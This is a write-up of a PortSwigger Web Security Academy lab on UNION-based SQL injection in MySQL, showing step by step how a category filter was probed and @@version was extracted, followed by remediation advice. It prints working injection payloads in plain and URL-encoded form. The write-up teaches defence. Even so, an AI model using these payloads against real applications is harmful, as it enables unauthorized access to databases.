# Lab 04: SQL Injection — Querying the Database Type and Version on MySQL and Microsoft

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Difficulty | Practitioner |
| Vulnerability | SQL Injection |
| Database | MySQL |
| Status | Solved |
| Official Lab | [Querying the database type and version on MySQL and Microsoft](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft) |

## 1. Objective

The objective was to exploit an SQL injection vulnerability in the product category filter to retrieve the database version.

The lab required the database to return the following exact string:

```text
8.0.42-0ubuntu0.20.04.1
```

## 2. Vulnerability Concept

SQL injection occurs when an application incorporates user-controlled input into an SQL query without properly handling that input.

An attacker can manipulate the query to execute additional SQL statements and retrieve information that the application was not designed to expose.

In this lab, I investigated the `category` parameter and used a UNION-based SQL injection technique.

The investigation involved:

- Identifying the vulnerable parameter.
- Determining the number of columns in the original query.
- Testing UNION compatibility.
- Using MySQL's `@@version` variable to retrieve database version information.

## 3. Initial Observation

I intercepted the request using Burp Suite and sent it to Repeater.

**Baseline request:**

```http
GET /filter?category=Pets HTTP/2
```

**Observation:**

- HTTP response: `200 OK`.
- The application displayed the Pets category.
- Four products were returned.
- The lab was initially marked as not solved.

The `category` parameter was selected as the injection point for further testing.

## 4. Methodology and Testing

### Step 1: Determine the number of columns

I used the `ORDER BY` technique to determine how many columns the original SQL query returned.

The initial tests using the `--` comment syntax produced HTTP 500 errors.

I also tested the following form:

```sql
Pets' ORDER BY 1 --
```

This still returned HTTP 500.

I then investigated MySQL's alternative single-line comment syntax, `#`.

**Test 1:**

```sql
Pets' ORDER BY 1%23
```

Result: HTTP 200 OK.

**Test 2:**

```sql
Pets' ORDER BY 2%23
```

Result: HTTP 200 OK.

**Test 3:**

```sql
Pets' ORDER BY 3%23
```

Result: HTTP 500.

**Conclusion:**

The first two ordinal positions were valid, while the third caused an error. This established that the original query returned exactly two columns.

### Step 2: Confirm UNION compatibility

After determining the column count, I tested whether the application accepted a UNION-based injection.

**Payload:**

```sql
Pets' UNION SELECT NULL,NULL#
```

**URL-encoded payload:**

```text
Pets%27%20UNION%20SELECT%20NULL%2CNULL%23
```

**Result:**

- HTTP 200 OK.
- The UNION query was accepted.
- The injected SELECT statement returned two columns.

**Explanation:**

A UNION query combines the results of two SELECT statements.

Both SELECT statements must return the same number of columns, with compatible data types in corresponding positions.

I used two `NULL` values because the original query returned two columns.

### Step 3: Retrieve the database version

With UNION compatibility confirmed, I used MySQL's `@@version` system variable to retrieve the database version.

**Payload:**

```sql
Pets' UNION SELECT @@version,NULL#
```

**URL-encoded payload:**

```text
Pets%27%20UNION%20SELECT%20%40%40version%2CNULL%23
```

**Explanation:**

- `UNION SELECT`: Appends another SELECT statement to the original query.
- `@@version`: Retrieves the MySQL server version.
- `NULL`: Supplies the second column required by the original query.
- `#`: Comments out the remaining SQL statement.

## 5. Results and Evidence

The application returned the following version string:

```text
8.0.42-0ubuntu0.20.04.1
```

This matched the exact version string specified in the lab hint.

The response displayed the retrieved value inside an additional table row:

```html
<tr>
    <th>8.0.42-0ubuntu0.20.04.1</th>
</tr>
```

After verification, the lab displayed:

**Congratulations, you solved the lab!**

## 6. Challenges and Lessons Learned

### Challenge: SQL comment syntax

My initial attempts using `--` returned HTTP 500 errors.

I investigated the issue and successfully used MySQL's `#` comment syntax, URL-encoded as `%23`.

### Key lessons

1. MySQL supports `ORDER BY` ordinal positions such as `ORDER BY 1` and `ORDER BY 2`.
2. `ORDER BY` can help determine the number of columns in an injectable query.
3. MySQL supports `#` as a single-line comment marker.
4. MySQL's `--` comment syntax requires whitespace or a control character after the second dash.
5. UNION-based SQL injection requires matching column counts.
6. The MySQL system variable `@@version` can expose database version information.

### Important distinction

MySQL and Microsoft SQL Server both support `ORDER BY` ordinal positions.

However, their comment syntax differs:

- MySQL: `#` or `-- ` (whitespace required after the dashes).
- Microsoft SQL Server: `--` (no whitespace requirement).

## 7. Security Impact

An attacker who successfully exploits this vulnerability may retrieve database version information.

Database version disclosure can help an attacker identify the backend technology and research potential weaknesses associated with that database version.

Depending on database permissions and the application's query structure, SQL injection may also expose sensitive application data.

## 8. Recommended Remediation

Developers should:

1. Use parameterized queries or prepared statements.
2. Avoid constructing SQL queries through string concatenation.
3. Never trust user-controlled input when building database queries.
4. Apply least-privilege permissions to database accounts.
5. Restrict unnecessary access to database metadata.
6. Avoid exposing detailed database errors to application users.

## 9. References

- [PortSwigger: SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger: UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [MySQL Documentation: Server System Variables](https://dev.mysql.com/doc/refman/8.0/en/server-system-variables.html)
- [Microsoft SQL Server Documentation](https://learn.microsoft.com/en-us/sql/)
